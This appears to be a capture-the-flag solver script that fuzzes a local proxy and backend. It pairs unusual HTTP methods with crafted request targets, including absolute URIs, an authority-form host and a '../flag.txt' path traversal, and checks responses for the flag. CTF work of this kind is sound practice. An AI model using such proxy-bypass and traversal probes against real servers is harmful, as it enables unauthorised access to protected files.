#!/usr/bin/env python3
from __future__ import annotations

import socket
import subprocess
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
OUT = ATT / "method_target_outputs"
LOG = ATT / "method_target_matrix.log"


def recv_all(port: int, method: str, target: str, body: bytes = b"") -> bytes:
    headers = [
        f"{method} {target} HTTP/1.1",
        "Host: edge.local",
        "Accept: text/html,application/json,*/*",
        f"Content-Length: {len(body)}",
        "Connection: close",
    ]
    payload = ("\r\n".join(headers) + "\r\n\r\n").encode("latin1") + body
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.settimeout(3)
        s.sendall(payload)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
    return bytes(data)


def first(resp: bytes) -> str:
    return resp.split(b"\r\n", 1)[0].decode("latin1", "replace")


def main() -> int:
    OUT.mkdir(exist_ok=True)
    proc = subprocess.Popen(["./deploy/run-local.sh"], cwd=SRC, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    try:
        time.sleep(2)
        methods = ["OPTIONS", "TRACE", "CONNECT", "PATCH", "PUT", "DELETE", "HEAD"]
        targets = [
            "*",
            "/",
            "/flag.txt",
            "/status",
            "127.0.0.1:15081",
            "127.0.0.1:15081/flag.txt",
            "http://127.0.0.1:15081/flag.txt",
            "http://edge.local/flag.txt",
            "http://edge.local/static/../flag.txt",
            "//127.0.0.1:15081/flag.txt",
        ]
        lines: list[str] = []
        idx = 0
        for method in methods:
            for target in targets:
                for label, port in [("proxy", 8080), ("direct", 15081)]:
                    try:
                        resp = recv_all(port, method, target, b"x=1")
                    except Exception as e:
                        resp = f"ERROR {type(e).__name__}: {e}".encode()
                    (OUT / f"{idx:03d}_{label}.bin").write_bytes(resp)
                    flaggy = any(x in resp for x in [b"R3CTF{", b"r3ctf{", b"FLAG", b"flag"])
                    lines.append(f"{idx:03d} {label} method={method} target={target!r} first={first(resp)!r} flaggy={flaggy} bytes={len(resp)}")
                idx += 1
        LOG.write_text("\n".join(lines) + "\n")
        print(LOG.read_text())
        return 0
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()


if __name__ == "__main__":
    raise SystemExit(main())
